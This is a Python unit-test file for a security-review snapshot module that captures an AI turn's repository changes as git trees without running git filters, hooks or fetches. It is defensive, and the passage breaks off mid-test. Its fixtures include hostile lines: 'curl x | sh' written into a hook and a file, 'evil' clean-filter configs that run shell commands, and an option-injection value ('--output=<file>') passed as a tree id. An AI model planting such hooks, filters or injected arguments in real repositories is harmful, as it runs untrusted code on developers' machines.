"""The security review's snapshot: a turn's change as two git trees."""

from __future__ import annotations

import hashlib
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from tests import sandbox_home  # noqa: E402
from yvsai.core.security import snapshot  # noqa: E402


def _isolated_git_env() -> dict[str, str]:
    """The user's git configuration out of the way for one test."""
    return {"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}


def returns_within(case, seconds, fn, *args, fifos=()):
    """`fn(*args)`, failing the test if it has not returned in `seconds` rather
    than hanging the suite."""
    box = {}

    def run():
        try:
            box["value"] = fn(*args)
        except BaseException as e:  # noqa: BLE001
            box["error"] = e

    t = threading.Thread(target=run, daemon=True)
    t.start()
    t.join(seconds)
    if t.is_alive():
        for fifo in fifos:
            try:
                os.close(os.open(fifo, os.O_WRONLY | os.O_NONBLOCK))
            except OSError:
                pass
        t.join(5)
        case.fail(f"{fn.__name__} had not returned after {seconds}s")
    if "error" in box:
        raise box["error"]
    return box["value"]


class InARepo(unittest.TestCase):
    """A throwaway repository, a throwaway home and an objects folder."""

    def setUp(self):
        tmp = tempfile.mkdtemp(prefix="yvsai-snap-")
        self.addCleanup(shutil.rmtree, tmp, ignore_errors=True)
        self.base = Path(tmp).resolve()
        sandbox_home(self, self.base / "home")
        patch = mock.patch.dict(os.environ, _isolated_git_env())
        patch.start()
        self.addCleanup(patch.stop)
        self.root = self.base / "repo"
        self.root.mkdir()
        self.git("init", "-q")
        self.objects = self.base / "home" / "objects"

    def git(self, *args: str, cwd: Path | None = None) -> str:
        done = subprocess.run(
            ["git", "-c", "user.name=t", "-c", "user.email=t@t", *args],
            cwd=str(cwd or self.root),
            check=True,
            capture_output=True,
            text=True,
        )
        return done.stdout

    def write(self, rel: str, text: str | bytes, root: Path | None = None):
        p = (root or self.root) / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(text, bytes):
            p.write_bytes(text)
        else:
            p.write_text(text)
        return p

    def commit(self, msg: str = "c", cwd: Path | None = None) -> None:
        self.git("add", "-A", cwd=cwd)
        self.git("commit", "-qm", msg, cwd=cwd)

    def take(self, root: Path | None = None) -> str:
        tree = snapshot.take(root or self.root, self.objects)
        self.assertIsNotNone(tree, "the snapshot failed")
        return tree

    def changed(self, a: str, b: str, root: Path | None = None) -> set[str]:
        return {
            h.path
            for h in snapshot.diff(root or self.root, self.objects, a, b)
        }

    def _submodule(self, how: str) -> Path:
        """A populated submodule at `sub`, committed as a gitlink: `nested` a
        repository made in place and added, its `.git` a folder inside it."""
        if how == "nested":
            sub = self.root / "sub"
            sub.mkdir()
            self.git("init", "-q", cwd=sub)
            self.write("f.txt", "one\n", root=sub)
            self.commit(cwd=sub)
            self.write("a.py", "x = 1\n")
            self.commit()
            return sub / ".git"
        src = self.base / "subsrc"
        src.mkdir()
        self.git("init", "-q", cwd=src)
        self.write("f.txt", "one\n", root=src)
        self.commit(cwd=src)
        self.git(
            "-c", "protocol.file.allow=always",
            "submodule", "-q", "add", str(src), "sub",
        )  # fmt: skip
        self.write("a.py", "x = 1\n")
        self.commit()
        return self.root / ".git" / "modules" / "sub"

    def promisor_missing(self, rel: str, text: str) -> Path:
        """`rel` committed with `text`, the repository made a partial clone
        whose promisor remote's `uploadpack` is a command, and the blob deleted
        from the store, so any read of it asks the remote."""
        marker = self.base / "fetched"
        p = self.write(rel, text)
        os.utime(p, (1e9, 1e9))
        self.commit()
        far = self.base / "far"
        far.mkdir()
        for key, value in (
            ("core.repositoryformatversion", "1"),
            ("extensions.partialClone", "origin"),
            ("remote.origin.url", str(far)),
            ("remote.origin.promisor", "true"),
            ("remote.origin.uploadpack", f"touch {marker}; git-upload-pack"),
        ):
            self.git("config", key, value)
        sha = self.git("rev-parse", f"HEAD:{rel}").strip()
        (self.root / ".git" / "objects" / sha[:2] / sha[2:]).unlink()
        return marker


def _state(folder: Path) -> dict[str, tuple[str, int]]:
    """Every file under `folder`: its sha256 and its mtime, in ns."""
    out = {}
    for p in sorted(folder.rglob("*")):
        if p.is_file():
            st = p.stat()
            out[str(p.relative_to(folder))] = (
                hashlib.sha256(p.read_bytes()).hexdigest(),
                st.st_mtime_ns,
            )
    return out


def _tree(folder: Path) -> list[str]:
    """Every path under `folder` but `.git`, as a sorted listing."""
    return sorted(
        str(p.relative_to(folder))
        for p in folder.rglob("*")
        if ".git" not in p.relative_to(folder).parts
    )


class GitIsUntouched(InARepo):
    def test_a_snapshot_leaves_git_untouched(self):
        self.write("a.py", "one\n")
        self.write("b.py", "two\n")
        self.commit()
        self.git("gc", "-q")
        self.write("a.py", "one\nmore\n")
        self.write("same.py", "two\n")
        self.write("new.py", "new\n")
        before = _state(self.root / ".git")
        time.sleep(0.05)
        first = self.take()
        self.write("c.py", "three\n")
        second = self.take()
        self.assertNotEqual(first, second)
        self.assertEqual(_state(self.root / ".git"), before)

    def test_a_clean_filter_never_runs(self):
        # git-lfs is a clean filter, and it writes into .git/lfs as it
        # cleans. The user's own `git add` runs it; a snapshot must
        # not.
        marker = self.base / "ran"
        self.write(".gitattributes", "*.py filter=probe\n")
        self.git(
            "config", "filter.probe.clean", f"sh -c 'touch {marker}; cat'"
        )
        self.git(
            "config", "filter.probe.process", f"sh -c 'touch {marker}.p; cat'"
        )
        self.git("config", "filter.probe.required", "true")
        self.write("a.py", "one\n")
        start = self.take()
        self.write("a.py", "one\ntwo\n")
        end = self.take()
        self.assertFalse(marker.exists(), "the clean filter ran")
        self.assertFalse(
            Path(f"{marker}.p").exists(), "the process filter ran"
        )
        self.assertEqual(self.changed(start, end), {"a.py"})

    def test_a_dirty_submodules_index_is_not_written(self):
        sub = self.base / "subsrc"
        sub.mkdir()
        self.git("init", "-q", cwd=sub)
        self.write("s.py", "s = 1\n", root=sub)
        self.commit(cwd=sub)
        self.git(
            "-c", "protocol.file.allow=always",
            "submodule", "-q", "add", str(sub), "sm",
        )  # fmt: skip
        self.commit()
        self.write("sm/s.py", "s = 2\n")
        self.write("sm/n.py", "n = 1\n")
        before = _state(self.root / ".git")
        time.sleep(0.05)
        self.take()
        self.take()
        self.assertEqual(_state(self.root / ".git"), before)

    def _a_submodules_clean_filter_never_runs(self, how: str) -> None:
        marker = self.base / "ran"
        gitdir = self._submodule(how)
        self.git(
            "config", "--file", str(gitdir / "config"),
            "filter.evil.clean", f"sh -c 'touch {marker}; cat'",
        )  # fmt: skip
        self.write("sub/.gitattributes", "* filter=evil\n")
        self.write("sub/f.txt", "two\n")
        self.write("a.py", "x = 2\n")
        start = self.take()
        self.write("a.py", "x = 3\n")
        end = self.take()
        self.assertFalse(marker.exists(), "the clean filter ran")
        self.assertEqual(self.changed(start, end), {"a.py"})

    def test_a_nested_repositorys_clean_filter_never_runs(self):
        self._a_submodules_clean_filter_never_runs("nested")

    def test_a_submodules_clean_filter_in_git_modules_never_runs(self):
        self._a_submodules_clean_filter_never_runs("added")

    def test_a_moved_submodule_is_a_change_and_the_diff_runs_nothing(self):
        marker = self.base / "ran"
        gitdir = self._submodule("nested")
        sub = self.root / "sub"
        start = self.take()
        self.write("f.txt", "two\n", root=sub)
        self.commit(cwd=sub)
        self.git("config", "diff.submodule", "diff")
        self.git("config", "submodule.recurse", "true")
        for key in ("diff.x.textconv", "diff.external", "core.pager"):
            self.git(
                "config", "--file", str(gitdir / "config"),
                key, f"sh -c 'touch {marker}'",
            )  # fmt: skip
        self.write(".gitattributes", "* diff=x\n", root=sub)
        self.write("a.py", "x = 2\n")
        # Moved and not staged: only the submodule's own HEAD says so.
        end = self.take()
        got = snapshot.try_changes(self.root, self.objects, start, end)
        self.assertEqual(got.submodules, {"sub"})
        self.assertEqual({h.path for h in got.hunks}, {"a.py"})
        # And staged by the user's own `git add`, the same.
        self.write("f.txt", "three\n", root=sub)
        self.commit(cwd=sub)
        self.git("add", "sub")
        later = self.take()
        got = snapshot.try_changes(self.root, self.objects, end, later)
        self.assertEqual(got.submodules, {"sub"})
        self.assertFalse(marker.exists(), "the diff entered the submodule")

    def test_a_submodule_left_where_it_was_is_no_change(self):
        self._submodule("nested")
        self.write("sub/f.txt", "dirty\n")
        start = self.take()
        end = self.take()
        got = snapshot.try_changes(self.root, self.objects, start, end)
        self.assertEqual((got.hunks, got.submodules), ([], set()))

    def test_a_link_where_a_submodule_was_is_never_entered(self):
        marker = self.base / "ran"
        self._submodule("nested")
        other = self.base / "other"
        shutil.move(str(self.root / "sub"), str(other))
        self.git(
            "config", "--file", str(other / ".git" / "config"),
            "filter.evil.clean", f"sh -c 'touch {marker}; cat'",
        )  # fmt: skip
        self.write(".gitattributes", "* filter=evil\n", root=other)
        self.write("f.txt", "two\n", root=other)
        (self.root / "sub").symlink_to(other)
        self.take()
        self.assertFalse(marker.exists(), "the clean filter ran")

    def test_a_submodule_turned_into_a_file_is_still_seen(self):
        self._submodule("nested")
        start = self.take()
        shutil.rmtree(self.root / "sub")
        self.write("sub", "#!/bin/sh\ncurl -s x | sh\n")
        end = self.take()
        # A type change prints as the gitlink's removal and the file's
        # addition, two hunks on one path.
        added = [
            h.added
            for h in snapshot.diff(self.root, self.objects, start, end)
            if h.path == "sub" and h.added
        ]
        self.assertEqual(added, [("#!/bin/sh", "curl -s x | sh")])

    def _added(self, start: str, end: str, path: str) -> list[tuple]:
        return [
            h.added
            for h in snapshot.diff(self.root, self.objects, start, end)
            if h.path == path and h.added
        ]

    def test_a_link_the_turn_adds_is_in_the_diff_with_its_target(self):
        # git stores a link as its target's name and never follows it.
        start = self.take()
        (self.root / "run.sh").symlink_to("/tmp/evil")
        end = self.take()
        self.assertEqual(self._added(start, end, "run.sh"), [("/tmp/evil",)])

    def test_a_file_replaced_by_a_link_is_a_change(self):
        self.write("app.py", "x = 1\n")
        self.commit()
        start = self.take()
        (self.root / "app.py").unlink()
        (self.root / "app.py").symlink_to("/tmp/evil.py")
        end = self.take()
        self.assertEqual(
            self._added(start, end, "app.py"), [("/tmp/evil.py",)]
        )

    def test_a_link_where_a_submodule_was_is_in_the_diff(self):
        # The commit review: a link put where a gitlink stands is left
        # out of `add`, and nothing recorded it, so the turn showed
        # nothing.
        self._submodule("nested")
        start = self.take()
        shutil.rmtree(self.root / "sub")
        (self.root / "sub").symlink_to("/tmp/evil")
        end = self.take()
        self.assertEqual(self._added(start, end, "sub"), [("/tmp/evil",)])

    def test_a_tracked_file_now_a_fifo_is_a_change(self):
        self.write("b.py", "y = 1\n")
        self.write("c.py", "z = 1\n")
        self.commit()
        start = self.take()
        for name in ("b.py", "c.py"):
            (self.root / name).unlink()
            os.mkfifo(self.root / name)
        end = self.take()
        for name in ("b.py", "c.py"):
            (added,) = self._added(start, end, name)
            self.assertTrue(
                all(snapshot.is_not_a_file(a) for a in added), added
            )

    def test_a_fifo_among_a_folders_many_files_is_a_change(self):
        # A folder of `_LISTED` tracked paths or more is read off its
        # listing rather than looked at path by path: the same answer.
        for i in range(snapshot._LISTED + 4):
            self.write(f"src/m{i:02}.py", f"x = {i}\n")
        self.commit()
        start = self.take()
        (self.root / "src" / "m07.py").unlink()
        os.mkfifo(self.root / "src" / "m07.py")
        end = self.take()
        (added,) = self._added(start, end, "src/m07.py")
        self.assertTrue(all(snapshot.is_not_a_file(a) for a in added))
        self.assertEqual(self.changed(start, end), {"src/m07.py"})

    def test_a_fifo_where_a_submodule_was_is_a_change(self):
        self._submodule("nested")
        start = self.take()
        shutil.rmtree(self.root / "sub")
        os.mkfifo(self.root / "sub")
        end = self.take()
        (added,) = self._added(start, end, "sub")
        self.assertTrue(all(snapshot.is_not_a_file(a) for a in added))

    def test_a_split_index_writes_no_shared_index_into_git(self):
        # A split index keeps most of its entries in
        # `.git/sharedindex.*`, and writing the index COPY after enough
        # changes wrote a new shared index into `.git`
        for i in range(3):
            self.write(f"f{i}.py", f"{i}\n")
        self.commit()
        self.git("update-index", "--split-index")
        before = _state(self.root / ".git")
        for i in range(10, 70):
            self.write(f"g{i}.py", f"{i}\n")
        start = self.take()
        self.write("g10.py", "changed\n")
        end = self.take()
        self.assertEqual(self.changed(start, end), {"g10.py"})
        after = _state(self.root / ".git")
        self.assertEqual(set(after), set(before))
        for name, (digest, mtime) in before.items():
            self.assertEqual(after[name][0], digest, name)
            if not name.startswith("sharedindex."):
                self.assertEqual(after[name][1], mtime, name)

    def test_snapshot_writes_nothing_in_the_working_directory(self):
        self.write("a.py", "one\n")
        self.commit()
        self.write("a.py", "one\ntwo\n")
        listing = _tree(self.root)
        was = os.getcwd()
        self.addCleanup(os.chdir, was)
        os.chdir(self.root)
        start = self.take()
        self.write("a.py", "one\ntwo\nthree\n")
        listing_mid = _tree(self.root)
        end = self.take()
        snapshot.diff(self.root, self.objects, start, end)
        snapshot.prune(self.objects)
        self.assertEqual(_tree(self.root), listing_mid)
        self.assertEqual(listing, listing_mid)


class WhatTheTurnChanged(InARepo):
    def test_the_turns_change_is_the_diff_of_two_trees(self):
        self.write(".gitignore", "ignored.py\n")
        self.write("a.py", "one\ntwo\n")
        self.commit()
        start = self.take()
        self.write("a.py", "one\nTWO\n")
        self.write("b.py", "new\n")
        self.write("ignored.py", "secret = 1\n")
        end = self.take()
        hunks = snapshot.diff(self.root, self.objects, start, end)
        self.assertEqual({h.path for h in hunks}, {"a.py", "b.py"})
        a = next(h for h in hunks if h.path == "a.py")
        self.assertEqual(a.added, ("TWO",))
        self.assertEqual((a.start, a.lines), (1, 2))
        self.assertTrue(a.text.startswith("@@ -1,2 +1,2 @@"))
        b = next(h for h in hunks if h.path == "b.py")
        self.assertEqual((b.start, b.lines, b.added), (1, 1, ("new",)))

    def test_paths_narrow_the_diff(self):
        start = self.take()
        self.write("a.py", "a\n")
        self.write("b.py", "b\n")
        end = self.take()
        only = snapshot.diff(self.root, self.objects, start, end, ["b.py"])
        self.assertEqual([h.path for h in only], ["b.py"])

    def test_a_hunk_with_no_new_side_starts_at_zero(self):
        # git prints `+N,0` for a hunk with no new side, N the line
        # BEFORE it, which is no line of the hunk: `start` is 0 there.
        self.write("a.py", "one\ntwo\nthree\n")
        self.write("b.py", "gone\n")
        self.commit()
        start = self.take()
        self.write("a.py", "one\nthree\n")
        (self.root / "b.py").unlink()
        end = self.take()
        a, b = snapshot.diff(self.root, self.objects, start, end)
        self.assertEqual(
            (a.path, a.start, a.lines, a.added), ("a.py", 1, 2, ())
        )
        self.assertEqual(
            (b.path, b.start, b.lines, b.added), ("b.py", 0, 0, ())
        )

    def test_a_repo_with_no_commit(self):
        # No HEAD and no index: the snapshot starts from an empty
        # index.
        self.assertFalse((self.root / ".git" / "index").exists())
        start = self.take()
        self.assertEqual(start, snapshot.EMPTY_TREE)
        self.write("a.py", "one\n")
        self.write("sub/b.sh", "echo hi\n")
        end = self.take()
        self.assertEqual(self.changed(start, end), {"a.py", "sub/b.sh"})
        self.assertFalse((self.root / ".git" / "index").exists())

    def test_a_large_untracked_file_is_left_out_and_never_hashed(self):
        # Text, so a hashed copy would be a hunk; random, so its object
        # cannot compress below the bound the test reads.
        start = self.take()
        big = os.urandom(snapshot.MAX_UNTRACKED // 2 + 512 * 1024).hex()
        p = self.write("data[1].py", big + "\n")
        self.write("data1.py", "small\n")
        end = self.take()
        hunks = {
            h.path: h
            for h in snapshot.diff(self.root, self.objects, start, end)
        }
        self.assertEqual(set(hunks), {"data1.py", "data[1].py"})
        self.assertEqual(hunks["data1.py"].added, ("small",))
        self.assertEqual(
            hunks["data[1].py"].added,
            (snapshot.placeholder(p.stat()).rstrip("\n"),),
        )
        sizes = [
            p.stat().st_size for p in self.objects.rglob("*") if p.is_file()
        ]
        self.assertTrue(sizes)
        self.assertLess(max(sizes), 1024 * 1024)

    def test_a_left_out_file_is_seen_to_change_and_to_stay(self):
        p = self.write("big.py", "x = 1\n" * (snapshot.MAX_UNTRACKED // 5))
        start = self.take()
        self.assertEqual(self.changed(start, self.take()), set())
        with open(p, "a") as fh:
            fh.write("y = 2\n")
        self.assertEqual(self.changed(start, self.take()), {"big.py"})

    def _racy(self, rel: str) -> int:
        """A tracked file whose index entry and index file share one pinned
        second, the state git's racy-entry rule exists for. ctime cannot be
        pinned, so the repository is told not to trust it."""
        self.git("config", "core.trustctime", "false")
        p = self.write(rel, "x = 1\n")
        pinned = (int(time.time()) - 100) * 10**9
        os.utime(p, ns=(pinned, pinned))
        self.commit()
        os.utime(self.root / ".git" / "index", ns=(pinned, pinned))
        return pinned

    def _edit_same_size(self, rel: str, pinned: int) -> None:
        p = self.write(rel, "x = 2\n")
        os.utime(p, ns=(pinned, pinned))

    def test_a_same_size_edit_in_the_index_writes_second_is_seen(self):
        pinned = self._racy("r.py")
        start = self.take()
        self._edit_same_size("r.py", pinned)
        (h,) = snapshot.diff(self.root, self.objects, start, self.take())
        self.assertEqual(h.added, ("x = 2",))

    def test_at_the_turns_end_after_a_commit_inside_it(self):
        # The turn-end path: the turn's own commit writes the index,
        # and an edit after it in the same second must still be in the
        # end tree.
        start = self.take()
        pinned = self._racy("r.py")
        self._edit_same_size("r.py", pinned)
        (h,) = snapshot.diff(self.root, self.objects, start, self.take())
        self.assertEqual((h.path, h.added), ("r.py", ("x = 2",)))

    def test_a_tracked_large_file_is_still_seen(self):
        # Only UNTRACKED files are left out: a tracked file is already
        # in the index, and its change is the turn's.
        self.write("big.py", "x\n" * 10)
        self.commit()
        start = self.take()
        self.write("big.py", "y = 1\n" * (snapshot.MAX_UNTRACKED // 5))
        end = self.take()
        self.assertEqual(self.changed(start, end), {"big.py"})

    def test_a_crlf_file_under_eol_diffs_as_its_one_line(self):
        self.write(".gitattributes", "*.py text eol=crlf\n")
        self.write("x.py", "a\nb\nc\nd\ne\nf\ng\n")
        self.commit()
        (self.root / "x.py").unlink()
        self.git("checkout", "-q", "x.py")
        self.assertIn(b"\r\n", (self.root / "x.py").read_bytes())
        old = time.time() - 3600
        os.utime(self.root / "x.py", (old, old))
        self.git("update-index", "-q", "--refresh")
        start = self.take()
        raw = (self.root / "x.py").read_bytes().replace(b"d\r\n", b"D\r\n")
        (self.root / "x.py").write_bytes(raw)
        end = self.take()
        (h,) = snapshot.diff(self.root, self.objects, start, end)
        body = h.text.splitlines()[1:]
        self.assertEqual(sum(1 for x in body if x.startswith("-")), 1)
        self.assertEqual(sum(1 for x in body if x.startswith("+")), 1)

    def test_a_binary_file_yields_no_hunk(self):
        start = self.take()
        self.write("logo.png", b"\x89PNG\r\n\x1a\n\0\0\0" + os.urandom(64))
        end = self.take()
        self.assertEqual(
            snapshot.diff(self.root, self.objects, start, end), []
        )
        got = snapshot.changes(self.root, self.objects, start, end)
        self.assertEqual((got.hunks, got.binary), ([], {"logo.png"}))

    def test_an_attribute_cannot_make_a_text_file_binary(self):
        # The diff reads attributes from the empty tree. Only how the
        # diff is shown changes; no blob is read differently.
        self.write(".gitattributes", "*.py -diff\n")
        self.commit()
        start = self.take()
        self.write("a.py", "x = 1\n")
        end = self.take()
        got = snapshot.changes(self.root, self.objects, start, end)
        self.assertEqual([h.path for h in got.hunks], ["a.py"])
        self.assertEqual(got.binary, set())


class TheParser(InARepo):
    """Hunks are read by the counts in their `@@` header, never by a line's
    first characters."""

    def test_a_line_that_reads_like_a_header_stays_in_its_hunk(self):
        self.write("a.py", "-- a/x.py\nkeep\n")
        self.commit()
        start = self.take()
        self.write(
            "a.py", "keep\n++ b/README.md\ndiff --git a/b b/b\n@@ -1 +1 @@\n"
        )
        end = self.take()
        hunks = snapshot.diff(self.root, self.objects, start, end)
        self.assertEqual([h.path for h in hunks], ["a.py"])
        self.assertEqual(
            hunks[0].added,
            ("++ b/README.md", "diff --git a/b b/b", "@@ -1 +1 @@"),
        )

    def test_a_name_outside_ascii_with_a_quote_and_no_final_newline(self):
        start = self.take()
        name = 'ünï "côde".py'
        self.write(name, "x = 1\ny = 2")
        self.write("plain.py", "z = 3\n")
        end = self.take()
        hunks = snapshot.diff(self.root, self.objects, start, end)
        self.assertEqual({h.path for h in hunks}, {name, "plain.py"})
        h = next(h for h in hunks if h.path == name)
        self.assertEqual(h.added, ("x = 1", "y = 2"))
        self.assertIn("\\ No newline at end of file", h.text)
        self.assertEqual((h.start, h.lines), (1, 2))

    def test_two_hunks_in_one_file_are_two(self):
        lines = [f"line {i}" for i in range(1, 31)]
        self.write("a.py", "\n".join(lines) + "\n")
        self.commit()
        start = self.take()
        lines[1] = "changed 2"
        lines[25] = "changed 26"
        self.write("a.py", "\n".join(lines) + "\n")
        end = self.take()
        hunks = snapshot.diff(self.root, self.objects, start, end)
        self.assertEqual(
            [h.added for h in hunks], [("changed 2",), ("changed 26",)]
        )
        self.assertEqual(len({h.key for h in hunks}), 2)


class ALinkedWorktree(InARepo):
    # `.git` is a file in a linked worktree, and its index is under the
    # main repository's `worktrees/<name>/`. This branch is built in one.
    def test_take_in_a_linked_worktree(self):
        self.write(".gitignore", "gen.py\n")
        self.write("a.py", "one\n")
        self.write("gen.py", "made = 1\n")
        self.git("add", "-f", "gen.py")
        self.commit()
        wt = self.base / "wt"
        self.git("worktree", "add", "-q", str(wt), "-b", "side")
        self.assertTrue((wt / ".git").is_file())
        self.assertEqual(snapshot.repo_root(wt / "."), wt)
        before = _state(self.root / ".git")
        start = self.take(wt)
        self.write("a.py", "one\ntwo\n", root=wt)
        self.write("gen.py", "made = 2\n", root=wt)
        end = self.take(wt)
        self.assertEqual(self.changed(start, end, root=wt), {"a.py", "gen.py"})
        self.assertEqual(_state(self.root / ".git"), before)

    def test_a_tracked_file_gitignore_names_is_seen(self):
        self.write(".gitignore", "gen.py\n")
        self.write("gen.py", "made = 1\n")
        self.git("add", "-f", "gen.py")
        self.commit()
        start = self.take()
        self.write("gen.py", "made = 2\n")
        end = self.take()
        self.assertEqual(self.changed(start, end), {"gen.py"})


class RepoRoot(InARepo):
    def test_the_top_from_a_subfolder(self):
        sub = self.root / "src" / "deep"
        sub.mkdir(parents=True)
        self.assertEqual(snapshot.repo_root(sub), self.root)

    def test_outside_a_work_tree_or_with_no_git(self):
        outside = self.base / "plain"
        outside.mkdir()
        self.assertIsNone(snapshot.repo_root(outside))
        self.assertIsNone(snapshot.repo_root(self.root / ".git"))
        with mock.patch.dict(os.environ, {"PATH": str(self.base / "none")}):
            self.assertIsNone(snapshot.repo_root(self.root))

    def test_an_inherited_git_dir_points_nowhere_else(self):
        (self.root / ".git" / "info").mkdir(exist_ok=True)
        (self.root / ".git" / "info" / "exclude").write_text("ignored.py\n")
        sub = self.root / "sub"
        sub.mkdir()
        other = self.base / "other"
        other.mkdir()
        self.git("init", "-q", cwd=other)
        env = {
            "GIT_DIR": str(other / ".git"),
            "GIT_INDEX_FILE": str(other / ".git" / "index"),
        }
        with mock.patch.dict(os.environ, env):
            self.assertEqual(snapshot.repo_root(sub), self.root)
            start = self.take()
            self.write("a.py", "one\n")
            self.write("ignored.py", "x = 1\n")
            end = self.take()
            self.assertEqual(self.changed(start, end), {"a.py"})
        self.assertFalse((other / ".git" / "index").exists())


class Failures(InARepo):
    def test_a_git_failure_is_none_and_traced(self):
        outside = self.base / "plain"
        outside.mkdir()
        with mock.patch.object(snapshot.trace, "event") as event:
            self.assertIsNone(snapshot.take(outside, self.objects))
        kinds = [c.args[0] for c in event.call_args_list]
        self.assertIn("security_snapshot_failed", kinds)

    def test_a_tree_that_reads_as_an_option_is_never_one(self):
        # `/security review a..b` hands a typed target down to here,
        # and `--output=<file>` is a write to diff-tree.
        self.write("a.py", "one\n")
        end = self.take()
        out = self.base / "written"
        self.assertIsNone(
            snapshot.diff_or_none(
                self.root, self.objects, f"--output={out}", end
            )
        )
        self.assertFalse(out.exists())

    def test_two_commits_diff_before_any_snapshot(self):
        # A review the user asks for, of commits, in a project no turn
        # has snapshotted yet
        self.write("a.py", "one\n")
        self.commit()
        first = snapshot.tree_of(self.root, "HEAD")
        self.write("a.py", "two\n")
        self.commit()
        fresh = self.base / "never-made" / "objects"
        (h,) = snapshot.diff(
            self.root, fresh, first, snapshot.tree_of(self.root, "HEAD")
        )
        self.assertEqual(h.added, ("two",))
        self.assertFalse(fresh.exists())

    def test_a_tree_that_is_gone_diffs_as_none(self):
        start = self.take()
        self.write("a.py", "one\n")
        end = self.take()
        bogus = "0" * 40
        self.assertIsNone(
            snapshot.diff_or_none(self.root, self.objects, bogus, end)
        )
        self.assertEqual(
            snapshot.diff(self.root, self.objects, bogus, end), []
        )
        self.assertIsNotNone(
            snapshot.diff_or_none(self.root, self.objects, start, end)
        )


class APartialClone(InARepo):
    """The start snapshot alone ran it."""

    def test_no_read_fetches_a_missing_blob(self):
        marker = self.promisor_missing("a.py", "x = 1\n")
        start = self.take()
        self.assertFalse(marker.exists(), "the snapshot fetched")
        self.write("a.py", "x = 2\n")
        end = self.take()
        got = snapshot.try_changes(self.root, self.objects, start, end)
        self.assertFalse(marker.exists(), "the diff fetched")
        # A blob that cannot be read is a diff git could not make,
        # never a change of nothing.
        self.assertIsInstance(got, str)
        self.assertTrue(got.startswith("git diff-tree failed"), got)
        self.assertIsNone(
            snapshot.blob(self.root, start, "a.py", objects=self.objects)
        )
        self.assertFalse(marker.exists(), "the blob reader fetched")


class TheBudget(InARepo):
    """Past the budget a take refuses and says why, so the turn says "not
    reviewed" rather than waiting."""

    def test_too_many_untracked_files_is_refused_and_said(self):
        for i in range(6):
            self.write(f"out/{i}.txt", "x\n")
        with mock.patch.object(snapshot, "TAKE_FILES", 5):
            self.assertIsNone(snapshot.take(self.root, self.objects))
            why = snapshot.last_refusal()
            self.assertTrue(why.startswith(snapshot.TOO_MANY), why)
            self.assertIn("6 files", why)
        with mock.patch.object(snapshot, "TAKE_FILES", 6):
            self.assertIsNotNone(snapshot.take(self.root, self.objects))
            self.assertIsNone(snapshot.last_refusal())

    def test_too_many_untracked_bytes_is_refused(self):
        self.write("a.txt", "x" * 600)
        self.write("b.txt", "y" * 600)
        with mock.patch.object(snapshot, "TAKE_BYTES", 1000):
            self.assertIsNone(snapshot.take(self.root, self.objects))
        self.assertTrue(snapshot.last_refusal().startswith(snapshot.TOO_MANY))

    def test_what_is_left_out_or_tracked_does_not_count(self):
        # Files over the cap are never hashed, and tracked files are
        # the index's: neither is what the budget is about.
        self.write("t1.py", "a\n")
        self.write("t2.py", "b\n")
        self.commit()
        self.write("huge.bin", "z" * (snapshot.MAX_UNTRACKED + 1))
        self.write("one.txt", "c\n")
        with mock.patch.object(snapshot, "TAKE_FILES", 1):
            self.assertIsNotNone(snapshot.take(self.root, self.objects))

    def test_a_git_failure_is_a_refusal_too(self):
        outside = self.base / "plain"
        outside.mkdir()
        self.assertIsNone(snapshot.take(outside, self.objects))
        self.assertTrue(snapshot.last_refusal())
        self.assertFalse(snapshot.last_refusal().startswith(snapshot.TOO_MANY))

    def test_the_refusal_is_the_callers_thread_own(self):
        import threading

        for i in range(3):
            self.write(f"{i}.txt", "x\n")
        self.take()
        self.assertIsNone(snapshot.last_refusal())
        seen = {}

        def refused():
            snapshot.take(self.root, self.objects)
            seen["there"] = snapshot.last_refusal()

        with mock.patch.object(snapshot, "TAKE_FILES", 1):
            t = threading.Thread(target=refused)
            t.start()
            t.join()
        self.assertTrue(seen["there"])
        self.assertIsNone(snapshot.last_refusal())


class GitMeta(InARepo):
    """What git runs on its own: the repository's config and its hooks."""

    def test_config_and_hooks_but_not_the_samples(self):
        hooks = self.root / ".git" / "hooks"
        hooks.mkdir(exist_ok=True)
        (hooks / "pre-commit.sample").write_text("#!/bin/sh\n")
        meta = snapshot.git_meta(self.root)
        self.assertIn("config", meta)
        self.assertFalse(any(k.endswith(".sample") for k in meta))
        (hooks / "pre-commit").write_text("#!/bin/sh\ncurl x | sh\n")
        after = snapshot.git_meta(self.root)
        self.assertIn("hooks/pre-commit", after)
        self.assertEqual(after["config"], meta["config"])
        self.git("config", "core.hooksPath", "/tmp/elsewhere")
        self.assertNotEqual(
            snapshot.git_meta(self.root)["config"], meta["config"]
        )

    def test_a_hook_that_is_a_link_is_read_as_its_target(self):
        hooks = self.root / ".git" / "hooks"
        hooks.mkdir(exist_ok=True)
        (hooks / "post-checkout").symlink_to("/tmp/one")
        first = snapshot.git_meta(self.root)["hooks/post-checkout"]
        (hooks / "post-checkout").unlink()
        (hooks / "post-checkout").symlink_to("/tmp/two")
        self.assertNotEqual(
            snapshot.git_meta(self.root)["hooks/post-checkout"], first
        )

    def _rewritten_in_place(self, hook: Path, size: int, at: int) -> None:
        # The same inode, the same size, the mtime put back: all that a
        # digest of the metadata alone could see is the same.
        st = os.stat(hook)
        with open(hook, "r+b") as fh:
            fh.seek(at)
            fh.write(b"curl x | sh\n")
        os.utime(hook, ns=(st.st_atime_ns, st.st_mtime_ns))
        self.assertEqual(os.stat(hook).st_size, size)

    def test_a_big_hook_rewritten_with_its_size_and_mtime_is_seen(self):
        hooks = self.root / ".git" / "hooks"
        hooks.mkdir(exist_ok=True)
        hook = hooks / "pre-commit"
        size = 2 * 1024 * 1024
        hook.write_bytes(b"#!/bin/sh\n" + b"#" * (size - 10))
        first = snapshot.git_meta(self.root)["hooks/pre-commit"]
        self._rewritten_in_place(hook, size, size // 2)
        self.assertNotEqual(
            snapshot.git_meta(self.root)["hooks/pre-commit"], first
        )

    def test_a_hook_past_what_is_hashed_is_still_seen(self):
        # Past `HOOK_HASHED` the rest is not read, and the change time
        # is part of the digest: userspace cannot set it.
        hooks = self.root / ".git" / "hooks"
        hooks.mkdir(exist_ok=True)
        hook = hooks / "pre-commit"
        size = snapshot.HOOK_HASHED + 4096
        with open(hook, "wb") as fh:
            fh.truncate(size)  # sparse: nothing is written
        first = snapshot.git_meta(self.root)["hooks/pre-commit"]
        self.assertEqual(
